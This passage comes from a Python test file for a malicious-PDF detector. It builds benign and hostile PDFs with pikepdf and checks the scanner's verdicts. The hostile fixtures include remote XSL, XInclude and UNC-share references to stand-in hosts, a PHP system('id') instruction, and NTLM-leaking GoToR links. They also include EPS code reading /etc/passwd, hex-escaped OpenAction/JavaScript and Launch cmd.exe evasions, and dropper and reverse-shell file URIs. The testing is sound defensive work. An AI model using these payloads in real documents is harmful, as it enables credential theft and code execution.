                    )
                )
            ),
        )
    )
    ef_plus_1p_gotor = _mutate_benign_pdf(
        lambda pdf: (
            pdf.Root.__setitem__(
                "/Names",
                pikepdf.Dictionary(
                    EmbeddedFiles=pikepdf.Dictionary(
                        Names=pikepdf.Array(
                            [
                                "notes.xml",
                                pdf.make_indirect(
                                    pikepdf.Dictionary(
                                        Type=pikepdf.Name.Filespec,
                                        F="notes.xml",
                                        UF="notes.xml",
                                        EF=pikepdf.Dictionary(F=pdf.make_stream(b'<?xml version="1.0"?><notes/>')),
                                    )
                                ),
                            ]
                        )
                    )
                ),
            ),
            pdf.pages[0].obj.__setitem__(
                "/Annots",
                pikepdf.Array(
                    [
                        pdf.make_indirect(
                            pikepdf.Dictionary(
                                Type=pikepdf.Name.Annot,
                                Subtype=pikepdf.Name.Link,
                                Rect=pikepdf.Array([10, 10, 80, 30]),
                                A=pikepdf.Dictionary(
                                    S=pikepdf.Name.GoToR, F="appendix.pdf", D=pikepdf.Array([0, pikepdf.Name.Fit])
                                ),
                            )
                        )
                    ]
                ),
            ),
        )
    )
    assert pt_engine.ingestion.ingest(ef_plus_1p_gotor)["structural_audit"]["verified_passive_embedded_files"] is False
    for bad_ef in (xml_onload, xml_pi_file, eps_ef, missing_ef_entry, ef_plus_1p_gotor):
        assert pt_engine.scan_bytes(bad_ef, explain=False).verdict == "MALICIOUS"
        assert ox_engine.scan_bytes(bad_ef, explain=False).verdict == "MALICIOUS"

    # GoToR with non-boolean /NewWindow 1 or true incremental orphan indirect container reference must fail closed
    def make_gotor_bad(orphan_ref: bool) -> bytes:
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as base_p:
            with pikepdf.new() as out_p:
                for _ in range(4):
                    out_p.pages.extend(base_p.pages)
                gotor = out_p.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Action,
                        S=pikepdf.Name.GoToR,
                        F="appendix.pdf",
                        D=pikepdf.Array([0, pikepdf.Name.Fit]),
                        **({} if orphan_ref else {"NewWindow": 1}),
                    )
                )
                gotor_num = gotor.objgen[0]
                out_p.pages[0].obj.Annots = pikepdf.Array(
                    [
                        out_p.make_indirect(
                            pikepdf.Dictionary(
                                Type=pikepdf.Name.Annot,
                                Subtype=pikepdf.Name.Link,
                                Rect=pikepdf.Array([10, 10, 80, 30]),
                                A=gotor,
                            )
                        )
                    ]
                )
                buf = io.BytesIO()
                out_p.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable)
                raw = buf.getvalue()
        if not orphan_ref:
            return raw
        with pikepdf.open(io.BytesIO(raw)) as saved_p:
            gotor_num = saved_p.pages[0].obj.Annots[0].A.objgen[0]
        m_root = _re.search(rb"/Root\s+(\d+\s+\d+\s+R)", raw)
        m_size = list(_re.finditer(rb"/Size\s+(\d+)", raw))
        m_sx = list(_re.finditer(rb"startxref\s+(\d+)\s+%%EOF", raw))
        assert m_root and m_size and m_sx
        orphan_id = int(m_size[-1].group(1))
        prev_sx = int(m_sx[-1].group(1))
        root_ref = m_root.group(1).decode("ascii")
        base = raw if raw.endswith(b"\n") else raw + b"\n"
        obj_off = len(base)
        obj_b = f"{orphan_id} 0 obj\n<< /Type /OrphanHolder /P {gotor_num} 0 R >>\nendobj\n".encode("ascii")
        xref_off = obj_off + len(obj_b)
        xref_b = (
            f"xref\n{orphan_id} 1\n{obj_off:010d} 00000 n \n"
            f"trailer\n<< /Size {orphan_id + 1} /Root {root_ref} /Prev {prev_sx} >>\n"
            f"startxref\n{xref_off}\n%%EOF\n"
        ).encode("ascii")
        return base + obj_b + xref_b

    for bad_gotor in (make_gotor_bad(orphan_ref=False), make_gotor_bad(orphan_ref=True)):
        assert pt_engine.scan_bytes(bad_gotor, explain=False).verdict == "MALICIOUS"
        assert ox_engine.scan_bytes(bad_gotor, explain=False).verdict == "MALICIOUS"


def test_live_3127_verifier_dual_row_schema_and_baseline_guard() -> None:
    from scripts.lab import verify_v4_1_live_3127_publisher_pdfs as v3127

    entry = {"id": "rfc-001", "source": "rfc", "sha256": "a" * 64, "bytes": 4096}
    fb = v3127._fallback_row(entry, "worker_timeout", True, True)
    v3127.validate_scan_row(fb, entry)

    scored = {
        **fb,
        "scan_completed": True,
        "status": "scored",
        "prediction_available": True,
        "verdict": "BENIGN",
        "raw_model_probability": 0.0012,
        "malware_probability": 0.0012,
        "score_source": "neural_calibrated",
        "confidence": "HIGH",
        "is_ood": False,
        "pages_count": 4,
        "latency_ms": 12.5,
        "conformal_state": "CERTIFIED_BENIGN",
        "prediction_set": ["BENIGN"],
        "p_benign": 0.91,
        "p_malicious": 0.001,
        "reject_for_cdr": False,
        "policy_reject_for_cdr": False,
        "taxonomy_detected_count": 0,
        "enforcement_reasons": [],
    }
    v3127.validate_scan_row(scored, entry)
    with pytest.raises(ValueError, match="refusing_unsafe_or_baseline_out_subdir"):
        v3127.run_host_cycle(v3127.REPO_ROOT / v3127.CANONICAL_RUN_REL, out_subdir="live_publisher_bulk_3127")


def test_v4_2_1_objstm_xml2rfc_svg_flate_asciihex_and_dual_use_research_hosts(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines

    # 1. >64 ObjStm streams + benign #20 font name must NOT trigger hex_escaped_trigger_evasion
    def add_70_objstms(pdf: pikepdf.Pdf) -> None:
        arr = pikepdf.Array()
        for idx in range(70):
            d = pdf.make_indirect(pikepdf.Dictionary(Note=f"item_{idx}", Sub=pikepdf.Name("/Times#20Roman")))
            arr.append(d)
        pdf.Root["/ExtraCatalogItems"] = arr

    raw_base = _mutate_benign_pdf(add_70_objstms)
    buf = io.BytesIO()
    with pikepdf.open(io.BytesIO(raw_base)) as p:
        p.save(
            buf,
            object_stream_mode=pikepdf.ObjectStreamMode.generate,
            stream_decode_level=pikepdf.StreamDecodeLevel.none,
        )
        for idx in range(70):
            os_st = p.make_stream(zlib.compress(f"{900 + idx} 0 << /Tag /Times#20New >>".encode("ascii")))
            os_st["/Type"] = pikepdf.Name.ObjStm
            os_st["/N"] = 1
            os_st["/First"] = len(f"{900 + idx} 0 ")
            os_st["/Filter"] = pikepdf.Name.FlateDecode
            p.Root[f"/ExtraOS{idx}"] = p.make_indirect(os_st)
        buf = io.BytesIO()
        p.save(buf)
    many_objstm_pdf = buf.getvalue()
    for eng in engines:
        ing = eng.ingestion.ingest(many_objstm_pdf)
        assert ing["evasion_unpack_audit"]["objstm_streams_unpacked"] >= 70
        assert ing["evasion_unpack_audit"]["objstm_unpack_complete"] is True
        assert eng.scan_bytes(many_objstm_pdf, explain=False).verdict == "BENIGN"

    # 2. RFC 8650 XML2RFC v3 with PIs, passive SVG, and prose schemes vs active XSL/SVG/PHP
    def make_companion_pdf(rel_name: str, payload: bytes) -> bytes:
        def edit(pdf: pikepdf.Pdf) -> None:
            pdf.pages[0].obj.Annots = pikepdf.Array(
                [
                    pdf.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.Link,
                            Rect=pikepdf.Array([10, 10, 50, 50]),
                            A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                        )
                    )
                ]
            )
            ef_stream = pdf.make_indirect(pdf.make_stream(payload))
            ef_stream["/Type"] = pikepdf.Name.EmbeddedFile
            fs = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Filespec,
                    F=rel_name,
                    UF=rel_name,
                    EF=pikepdf.Dictionary(F=ef_stream, UF=ef_stream),
                )
            )
            pdf.Root.Names = pikepdf.Dictionary(EmbeddedFiles=pikepdf.Dictionary(Names=pikepdf.Array([rel_name, fs])))
            pdf.Root.AF = pikepdf.Array([fs])

        return _mutate_benign_pdf(edit)

    rfc_v3_svg_xml = (
        b'<?xml version="1.0" encoding="utf-8"?>\n'
        b'<?xml-model href="rfc7991bis.rnc" type="application/xml-ng-compact-syntax"?>\n'
        b'<?rfc toc="yes"?>\n'
        b'<rfc version="3" docName="draft-ietf-httpbis-99"><middle><section>'
        b"<t>Prose mentions javascript:alert(1), data:text/html, file:///etc/hosts, and &lt;script&gt; tags.</t>"
        b'<artwork type="svg"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 40">'
        b'<defs><g id="box"><rect x="0" y="0" width="20" height="20"/></g></defs>'
        b'<use href="#box"/><text x="5" y="15">Packet</text></svg></artwork>'
        b"</section></middle></rfc>\n"
    )
    tex_subdir_bytes = b"\\section{Results}\\label{data:tab1}\\ref{file:sec2}\nPlain LaTeX source.\n"
    for ok_pdf in (
        make_companion_pdf("rfc9500.xml", rfc_v3_svg_xml),
        make_companion_pdf("sections/results.tex", tex_subdir_bytes),
    ):
        for eng in engines:
            assert eng.ingestion.ingest(ok_pdf)["structural_audit"]["verified_passive_embedded_files"] is True
            assert eng.scan_bytes(ok_pdf, explain=False).verdict == "BENIGN"

    for bad_xml in (
        b'<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?><rfc/>',
        b'<?xml version="1.0"?><?xml-model href="https://evil.com\\.w3.org/evil.rng"?><rfc/>',
        b'<?xml version="1.0"?><?xml-model href="rfc7991bis.rnc" href=http://evil.com/b.rng?><rfc/>',
        b'<?xml version="1.0"?><?php system("id"); ?><rfc/>',
        b'<?xml version="1.0"?><?\xcf\x80 bad?><rfc/>',
        b'<?xml version="1.0"?><rfc><artwork type="svg"><svg onload="alert(1)"/></artwork></rfc>',
        b'<?xml version="1.0"?><rfc><artwork type="svg"><svg><use href="https://evil.example/x.svg#a"/></svg></artwork></rfc>',
        b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:import href="\\\\198.51.100.9\\share\\evil.xsl"/></xsl:stylesheet>',
        b'<?xml version="1.0"?><rfc xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="\\\\198.51.100.9\\share\\secret.xml" parse="text"/></rfc>',
    ):
        bad_pdf = make_companion_pdf("bad.xml", bad_xml)
        for eng in engines:
            assert eng.ingestion.ingest(bad_pdf)["structural_audit"]["verified_passive_embedded_files"] is False
            assert eng.scan_bytes(bad_pdf, explain=False).verdict == "MALICIOUS"

    # 3. Stream-interior EmbeddedFile prose token must not corroborate gated_fusion
    prose_ef_pdf = _mutate_benign_pdf(
        lambda pdf: (
            _append_page_stream(pdf, pdf.pages[0].obj, b"\nBT (Spec discusses /EmbeddedFile dictionary) Tj ET\n"),
            pdf.pages[0].obj.__setitem__(
                "/Annots",
                pikepdf.Array(
                    [
                        pdf.make_indirect(
                            pikepdf.Dictionary(
                                Type=pikepdf.Name.Annot,
                                Subtype=pikepdf.Name.Link,
                                Rect=pikepdf.Array([10, 10, 50, 50]),
                                A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                            )
                        )
                    ]
                ),
            ),
        )
    )
    for eng in engines:
        res_pef = eng.scan_bytes(prose_ef_pdf, explain=False)
        assert res_pef.verdict == "BENIGN"
        assert res_pef.forensic_dossier["uri_ml_analysis"]["gated_fusion_triggered"] is False

    # 4. Dual-use research/code hosts, gov .zip & login exemptions, RFC5737 standalone IP, and file:#fragment
    assert is_bare_dual_use_hosted_uri("https://github.com/pytorch/pytorch/commit/a1b2c3d4e5f60718293a") is True
    assert is_bare_dual_use_hosted_uri("https://colab.research.google.com/drive/1AbCdEfGhIjKlMnOpQrStUvWxYz") is True
    assert is_bare_dual_use_hosted_uri("https://zenodo.org/records/10987654") is True
    assert is_bare_dual_use_hosted_uri("https://cdn.web.archive.org/web/2024/index.html") is True
    assert is_bare_dual_use_hosted_uri("https://github.com/org/repo/releases/download/v1/dropper.exe") is False
    assert is_bare_dual_use_hosted_uri("https://user1.github.io/paypal/home.html") is False
    assert is_bare_public_shortener_uri("https://aka.ms/paypal-home") is False
    assert is_allowlisted_uri("https://www.ripe.net/publications/docs/ripe-772") is True
    assert is_allowlisted_uri("https://evil.com\\.nist.gov/guide") is False
    assert is_allowlisted_uri("https://evil.com%5c.nist.gov/guide") is False
    assert is_suspicious_uri("https://evil.com\\.login.gov/sign-in/verify-account")[0] is True
    assert is_suspicious_uri("https://evil.com\\.nist.gov/malware.zip")[0] is True
    assert is_suspicious_uri("https://paypal-verify.evil.com%5c.paypal.com/portal")[0] is True
    assert is_suspicious_uri("https://microsoft-sso-reauth.z13.web.core.windows.net/home")[0] is True
    assert is_suspicious_uri("https://microsoft-account-alert.eastus.cloudapp.azure.com/home")[0] is True
    assert is_suspicious_uri("https://google-security-alert.googleusercontent.com/view")[0] is True
    assert is_suspicious_uri("https://csrc.nist.gov/CSRC/media/Projects/post-quantum/round-3.zip") == (False, [])
    assert is_suspicious_uri("https://login.max.gov/cas/ user".strip().split()[0]) == (False, [])
    assert is_suspicious_uri("http://192.0.2.10:8080/api/v1/items") == (False, [])
    assert "raw_ip_host" in is_suspicious_uri("http://1.1.1.1/dns-query")[1]
    assert is_suspicious_uri("file:///path/to/spec.txt#section-3.2") == (False, [])
    assert is_suspicious_uri("file:///bin/sh")[0] is True
    assert is_suspicious_uri("file:///usr/bin/python3")[0] is True
    assert is_suspicious_uri("file:///tmp/phish.html#section-1")[0] is True
    from malpdf.scanner.forensic import _has_hex_escape_inspection_gap
    from malpdf.scanner.uri_lexical import uri_provenance_key

    assert uri_provenance_key("https://bit.ly/") == uri_provenance_key("https://bit.ly")
    assert _has_hex_escape_inspection_gap({"objstm_unpack_complete": False, "hex_escaped_triggers": []}) is True

    # 5. Verified uncompressed stream containing endstream/endobj vs malformed /Open#Action escape
    with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as p_uncomp:
        raw_lit_st = p_uncomp.make_stream(b"% TeX comment mentioning endobj and endstream in raw source\n")
        p_uncomp.Root["/CiteAnchor"] = pikepdf.Name("/cite.paper#sec1")
        p_uncomp.Root["/RawNoteStream"] = p_uncomp.make_indirect(raw_lit_st)
        b_uncomp = io.BytesIO()
        p_uncomp.save(
            b_uncomp,
            object_stream_mode=pikepdf.ObjectStreamMode.disable,
            compress_streams=False,
            stream_decode_level=pikepdf.StreamDecodeLevel.none,
        )
    uncomp_pdf = b_uncomp.getvalue().replace(b"/cite.paper#23sec1", b"/cite.paper#sec1")
    for eng in engines:
        ev_u = eng.ingestion.ingest(uncomp_pdf)["evasion_unpack_audit"]
        assert ev_u["hex_escaped_syntax_evasion"] is False
        assert eng.scan_bytes(uncomp_pdf, explain=False).verdict == "BENIGN"

    malformed_launch = uncomp_pdf.replace(b"/CiteAnchor", b"/Launch#   ", 1)
    escaped_launch = uncomp_pdf.replace(b"/CiteAnchor", b"/#4caunch  ", 1)
    for bad_escape_pdf in (malformed_launch, escaped_launch):
        for eng in engines:
            assert eng.scan_bytes(bad_escape_pdf, explain=False).verdict == "MALICIOUS"

    from malpdf.scanner.ingestion import _scan_syntax_hex_escaped_triggers

    for smuggled in (
        b"%PDF-1.7\n% 1 0 obj << /Type /Catalog /#4fpenAction << /#53 /#4aavaScript >> >> endobj\n",
        b"%PDF-1.7\n(junk 1 0 obj << /Type /Catalog /#4fpenAction << /#53 /#4aavaScript >> >> endobj )\n",
    ):
        _, s_ok, s_ev, _ = _scan_syntax_hex_escaped_triggers(smuggled, expected_streams=0, allow_streams=True)
        assert s_ok is False and s_ev is True


def test_v4_2_2_incremental_xref_font_sync_flush_windows_file_and_embedall_pdf(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    from malpdf.scanner.ingestion import _raw_fallback_hex_escaped_triggers

    # 1. Incremental-revision PDF (startxref >= 2, skipped_streams > expected_streams) with XMP EmbeddedFile prose
    base_bytes = load_real_benign_bytes()
    with pikepdf.open(io.BytesIO(base_bytes)) as pdf:
        xmp_v1 = (
            b'<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>'
            b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
            b'<rdf:Description rdf:about="" xmlns:dc="http://purl.org/dc/elements/1.1/">'
            b"<dc:format>PDF/A schema property /EmbeddedFile v1</dc:format>"
            b'</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end="w"?>'
        )
        meta_s = pdf.make_stream(xmp_v1)
        meta_s["/Type"] = pikepdf.Name.Metadata
        meta_s["/Subtype"] = pikepdf.Name.XML
        pdf.Root.Metadata = meta_s
        pdf.pages[0].obj.Annots = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([10, 10, 50, 50]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                    )
                )
            ]
        )
        b_rev1 = io.BytesIO()
        pdf.save(b_rev1, compress_streams=False, fix_metadata_version=False)
    rev1_bytes = b_rev1.getvalue()
    # Append valid incremental revision 2 updating Metadata stream so skipped_streams > len(pdf.objects streams)
    with pikepdf.open(io.BytesIO(rev1_bytes)) as p_r1:
        meta_objnum, meta_gen = p_r1.Root.Metadata.objgen
        root_objnum, root_gen = p_r1.Root.objgen
        max_obj = len(p_r1.objects) + 2
    prev_xref = rev1_bytes.rfind(b"startxref")
    prev_off = int(rev1_bytes[prev_xref + 9 :].split()[0])
    xmp_v2 = xmp_v1.replace(b"/EmbeddedFile v1", b"/EmbeddedFile v2")
    obj_off = len(rev1_bytes)
    new_obj = (
        f"{meta_objnum} {meta_gen} obj\n<< /Type /Metadata /Subtype /XML /Length {len(xmp_v2)} >>\nstream\n".encode(
            "ascii"
        )
        + xmp_v2
        + b"\nendstream\nendobj\n"
    )
    xref_off = obj_off + len(new_obj)
    xref_blk = (
        f"xref\n0 1\n0000000000 65535 f \n{meta_objnum} 1\n{obj_off:010d} {meta_gen:05d} n \n"
        f"trailer\n<< /Size {max_obj} /Root {root_objnum} {root_gen} R /Prev {prev_off} >>\n"
        f"startxref\n{xref_off}\n%%EOF\n"
    ).encode("ascii")
    inc_pdf = rev1_bytes + new_obj + xref_blk
    assert inc_pdf.count(b"startxref") == 2
    assert b"PDF/A schema property /EmbeddedFile v1" in inc_pdf
    assert b"PDF/A schema property /EmbeddedFile v2" in inc_pdf
    assert _raw_fallback_hex_escaped_triggers(b"<< /Type /ObjStm /AcroForm 2 0 R /OpenAction 3 0 R >>") == set()
    assert _raw_fallback_hex_escaped_triggers(b"<< /#4fpenAction 3 0 R >>") == {"OpenAction"}
    for eng in engines:
        ing_inc = eng.ingestion.ingest(inc_pdf)
        assert ing_inc["evasion_unpack_audit"]["hex_escaped_syntax_evasion"] is False
        assert ing_inc["evasion_unpack_audit"]["hex_escaped_triggers"] == []
        res_inc = eng.scan_bytes(inc_pdf, explain=False)
        assert res_inc.verdict == "BENIGN"

    # Fake stream smuggling #4fpenAction inside incremental PDF must STILL trigger MALICIOUS
    fake_inc = inc_pdf.replace(
        b"PDF/A schema property /EmbeddedFile v1",
        b"99 0 obj << /#4fpenAction << /S /#4aavaScript /#4a#53 (app.alert(1)) >> >> endobj",
    )
    for eng in engines:
        assert eng.scan_bytes(fake_inc, explain=False).verdict == "MALICIOUS"

    # 2. ASCIIHex-then-Flate (/Filter [/ASCIIHexDecode /FlateDecode]) + %!PS-Adobe- Type1 + Z_SYNC_FLUSH SFNT
    sfnt_bytes = _build_valid_minimal_sfnt()

    def attach_font(raw_body: bytes, font_key: str, filters: object) -> bytes:
        with pikepdf.open(io.BytesIO(base_bytes)) as pdf:
            f_st = pdf.make_stream(b"")
            f_st.write(raw_body, filter=filters)
            if font_key == "/FontFile2":
                f_st["/Length1"] = len(sfnt_bytes)
            fd = pikepdf.Dictionary(
                Type=pikepdf.Name.FontDescriptor,
                FontName=pikepdf.Name("/GPOSubset"),
                Flags=32,
                FontBBox=pikepdf.Array([0, 0, 500, 500]),
                ItalicAngle=0,
                Ascent=500,
                Descent=0,
                CapHeight=500,
                StemV=80,
            )
            fd[font_key] = pdf.make_indirect(f_st)
            font_obj = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Font,
                    Subtype=pikepdf.Name.TrueType if font_key == "/FontFile2" else pikepdf.Name.Type1,
                    BaseFont=pikepdf.Name("/GPOSubset"),
                    FontDescriptor=pdf.make_indirect(fd),
                )
            )
            res = pdf.pages[0].obj.get("/Resources")
            if not isinstance(res, pikepdf.Dictionary):
                res = pikepdf.Dictionary()
                pdf.pages[0].obj.Resources = res
            fonts = res.get("/Font")
            if not isinstance(fonts, pikepdf.Dictionary):
                fonts = pikepdf.Dictionary()
                res["/Font"] = fonts
            fonts["/F98"] = font_obj
            out = io.BytesIO()
            pdf.save(
                out,
                object_stream_mode=pikepdf.ObjectStreamMode.disable,
                compress_streams=False,
                stream_decode_level=pikepdf.StreamDecodeLevel.none,
            )
            return out.getvalue()

    ps_adobe_t1 = b"%!PS-Adobe-3.0 Resource-Font\n/FontName /GPOSubset def\ncurrentfile eexec\n0000\ncleartomark\n"
    ahx_flate_raw = zlib.compress(ps_adobe_t1).hex().encode("ascii") + b">>\r\n"
    ahx_first_pdf = attach_font(
        ahx_flate_raw,
        "/FontFile",
        pikepdf.Array([pikepdf.Name.ASCIIHexDecode, pikepdf.Name.FlateDecode]),
    )
    c_obj = zlib.compressobj()
    sync_flate_sfnt = c_obj.compress(sfnt_bytes) + c_obj.flush(zlib.Z_SYNC_FLUSH)
    sync_flush_pdf = attach_font(sync_flate_sfnt, "/FontFile2", pikepdf.Name.FlateDecode)
    for ok_font_pdf in (ahx_first_pdf, sync_flush_pdf):
        for eng in engines:
            assert eng.ingestion.ingest(ok_font_pdf)["codec_anomalies"] == []
            assert eng.scan_bytes(ok_font_pdf, explain=False).verdict == "BENIGN"

    # Truncated Z_SYNC_FLUSH missing SFNT table tail must STILL fail closed
    c_bad = zlib.compressobj()
    trunc_sync_sfnt = c_bad.compress(sfnt_bytes[:-32]) + c_bad.flush(zlib.Z_SYNC_FLUSH)
    bad_sync_pdf = attach_font(trunc_sync_sfnt, "/FontFile2", pikepdf.Name.FlateDecode)
    for eng in engines:
        assert len(eng.ingestion.ingest(bad_sync_pdf)["codec_anomalies"]) >= 1
        assert eng.scan_bytes(bad_sync_pdf, explain=False).verdict == "MALICIOUS"

    # 3. Windows drive file:///C:/ authoring path, /tmp passive doc, Google Drive & GitHub org URLs, and figure .pdf
    assert is_suspicious_uri("file:///C:/Users/researcher/Documents/nasa_report.pdf") == (False, [])
    assert is_suspicious_uri("file:///tmp/xml2rfc-work/draft-ietf-spec.txt#section-2") == (False, [])
    assert is_suspicious_uri("file:///path/to/file") == (False, [])
    assert is_suspicious_uri("file:///C:/Windows/System32/cmd.exe")[0] is True
    assert is_suspicious_uri("file:///C:/Users/victim/AppData/Roaming/payload.txt")[0] is True
    assert is_suspicious_uri("file:///tmp/phish.html#section-1")[0] is True
    assert is_bare_dual_use_hosted_uri("https://drive.google.com/file/d/1AbCdEfGhIjKlMnOpQrStUvWxYz012345/view") is True
    assert is_bare_dual_use_hosted_uri("https://github.com/google/jax/tree/main/jax") is True
    assert is_bare_dual_use_hosted_uri("https://s3.us-west-2.amazonaws.com/research-data/table1.csv") is True
    assert is_bare_dual_use_hosted_uri("https://drive.google.com/file/d/1AbCd/login-verify-wallet") is False

    # Passive 1-page figure .pdf companion vs active JS figure .pdf companion
    with pikepdf.open(io.BytesIO(base_bytes)) as p_fig:
        del p_fig.pages[1:]
        if "/Outlines" in p_fig.Root:
            del p_fig.Root["/Outlines"]
        if "/OpenAction" in p_fig.Root:
            del p_fig.Root["/OpenAction"]
        if "/Names" in p_fig.Root:
            del p_fig.Root["/Names"]
        for pg in p_fig.pages:
            if "/Annots" in pg.obj:
                del pg.obj["/Annots"]
        b_fig = io.BytesIO()
        p_fig.save(b_fig)
    clean_fig_bytes = b_fig.getvalue()
    with pikepdf.open(io.BytesIO(clean_fig_bytes)) as p_bad_fig:
        p_bad_fig.Root.OpenAction = pikepdf.Dictionary(S=pikepdf.Name.JavaScript, JS="app.alert(1)")
        b_bad_fig = io.BytesIO()
        p_bad_fig.save(b_bad_fig)
    bad_fig_bytes = b_bad_fig.getvalue()

    def attach_companion(fname: str, payload: bytes) -> bytes:
        def edit(pdf: pikepdf.Pdf) -> None:
            ef_st = pdf.make_indirect(pdf.make_stream(payload))
            ef_st["/Type"] = pikepdf.Name.EmbeddedFile
            fs = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Filespec,
                    F=fname,
                    UF=fname,
                    EF=pikepdf.Dictionary(F=ef_st, UF=ef_st),
                )
            )
            pdf.Root.Names = pikepdf.Dictionary(EmbeddedFiles=pikepdf.Dictionary(Names=pikepdf.Array([fname, fs])))
            pdf.pages[0].obj.Annots = pikepdf.Array(
                [
                    pdf.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.Link,
                            Rect=pikepdf.Array([10, 10, 50, 50]),
                            A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                        )
                    )
                ]
            )

        return _mutate_benign_pdf(edit)

    ok_fig_host = attach_companion("figures/plot1.pdf", clean_fig_bytes)
    bad_fig_host = attach_companion("figures/evil.pdf", bad_fig_bytes)
    for eng in engines:
        assert eng.ingestion.ingest(ok_fig_host)["structural_audit"]["verified_passive_embedded_files"] is True
        assert eng.scan_bytes(ok_fig_host, explain=False).verdict == "BENIGN"
        assert eng.ingestion.ingest(bad_fig_host)["structural_audit"]["verified_passive_embedded_files"] is False
        assert eng.scan_bytes(bad_fig_host, explain=False).verdict == "MALICIOUS"

    # 4. Round-4 adversarial security concrete cases (MF-1..MF-5)
    import time as _time

    from malpdf.scanner.ingestion import (
        _BENIGN_ASCIIHEX_FONT_TRAILER_RE,
        _is_valid_passive_companion_payload,
        _is_valid_passive_figure_pdf,
        _scan_syntax_hex_escaped_triggers,
    )

    # MF-1: Linear-time ReDoS immunity on Type1 comment trailer
    t0 = _time.perf_counter()
    assert _BENIGN_ASCIIHEX_FONT_TRAILER_RE.fullmatch(b"cleartomark" + b"%" * 200 + b"\r\nX") is None
    assert (_time.perf_counter() - t0) < 0.05

    # MF-2: Preceding /Metadata dict must never bleed into following /ObjStm stream
    with pikepdf.open(io.BytesIO(clean_fig_bytes)) as p_mf2:
        b_mf2 = io.BytesIO()
        p_mf2.save(b_mf2, compress_streams=False)
    mf2_base = b_mf2.getvalue()
    mf2_attack = (
        mf2_base
        + b"\n% gap\nstream\nx\nendstream\n"
        + b"950 0 obj\n<< /Type /Metadata /Subtype /XML >>\nendobj\n"
        + b"951 0 obj\n<< /Type /ObjStm /N 1 /First 6 /Length 80 >>\nstream\n"
        + b"952 0 << /JS (1) /JavaScript 1 /Launch 1 /EmbeddedFile 1 /XFA 1 /OpenAction 1 >>\nendstream\nendobj\n"
        + b"startxref\n9\n%%EOF\n"
    )
    for eng in engines:
        assert eng.ingestion.ingest(mf2_attack)["structural_audit"]["stream_interior_tokens"] == {}

    # MF-3: Direct Page['/Annots'] /GoToR in ObjectStream figure .pdf & octal cvn load exec in .eps
    with pikepdf.open(io.BytesIO(clean_fig_bytes)) as p_gotor_fig:
        p_gotor_fig.pages[0].obj["/Annots"] = pikepdf.Array(
            [
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([0, 0, 100, 100]),
                    A=pikepdf.Dictionary(
                        S=pikepdf.Name.GoToR,
                        F="\\\\198.51.100.99\\ntlm\\leak.pdf",
                        D=pikepdf.Array([0, pikepdf.Name.Fit]),
                    ),
                )
            ]
        )
        b_gf = io.BytesIO()
        p_gotor_fig.save(b_gf, object_stream_mode=pikepdf.ObjectStreamMode.generate)
    assert _is_valid_passive_figure_pdf(b_gf.getvalue()) is False
    ok_eps = b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n/m { moveto } bind def\n0 0 m 50 50 lineto stroke showpage\n"
    assert _is_valid_passive_companion_payload(ok_eps, ".eps") is True
    for bad_eps in (
        b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n(/etc/passwd) (r) (\\146\\151\\154\\145) cvn load exec\nshowpage\n",
        b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n(/etc/passwd)run/x\nshowpage\n",
        b"%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n(/etc/passwd)(r)/file load true exch if\nshowpage\n",
    ):
        assert _is_valid_passive_companion_payload(bad_eps, ".eps") is False

    # MF-4: SPA #fragment phishing/dropper bypass on dual-use & shortener hosts
    for spa_evil in (
        "https://client-files.pages.dev/#/docusign/sign-in/dropper.exe",
        "https://doc-view.web.app/#/microsoft/login/verify-account",
    ):
        assert is_bare_dual_use_hosted_uri(spa_evil) is False
        assert is_suspicious_uri(spa_evil)[0] is True
    assert is_bare_public_shortener_uri("https://bit.ly/3xAbCd#/paypal/login") is False
    assert is_bare_dual_use_hosted_uri("https://github.com/google/jax#installation") is True

    # MF-5: Extensionless POSIX binary paths & malformed # inside smuggled comment obj
    for bad_local in (
        "file:///var/tmp/reverse_shell",
        "file:///private/tmp/macho_dropper",
        "file:///Users/victim/Downloads/macos_payload",
        "file:///usr/libexec/security_helper",
    ):
        assert is_suspicious_uri(bad_local)[0] is True
    smug_m5, ok_m5, ev_m5, _ = _scan_syntax_hex_escaped_triggers(
        b"%PDF-1.7\n% 1 0 obj << /Type /Catalog /Open#Action << /S /Launch# /F (cmd.exe) >> >> endobj\n",
        expected_streams=0,
        allow_streams=True,
    )
